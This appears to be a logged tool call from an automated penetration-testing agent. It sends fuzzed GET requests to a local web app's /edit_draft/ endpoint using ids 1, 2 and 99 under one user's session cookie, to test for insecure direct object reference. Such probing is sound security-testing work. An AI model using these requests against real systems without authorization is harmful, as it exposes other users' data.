# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"同一普通用户会话下对照越权对象1、自身对象2、不存在对象99，取完整报文","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":1,"fuzztag":true,"headers":{"Cookie":"session=.eJwlzjkOwkAMAMC_bE2xh7325jORT0GbkArxdyLRTzGfsucR57Ns7-OKR9lfXraiabwYzT0kcQ1qYkxmLWYiEoEDTQ7rrtA75qhLuIUoQL1Ft-oBTXMimEqwV-BKgYgLMym8p3vmEB9MCKwC4nyjubCG1nJHrjOO_2aU7w87yjB-.axTwYw.2VfkHzjeYMYaNU6dw1Ss4_Gc-JA"},"max-body-size":2200,"method":"GET","save-packet":true,"timeout":10,"url":"http://127.0.0.1:5003/edit_draft/{{params(id)}}","variables":{"id":["1","2","99"]}},"identifier":"idor_diff_full_packets"}
```

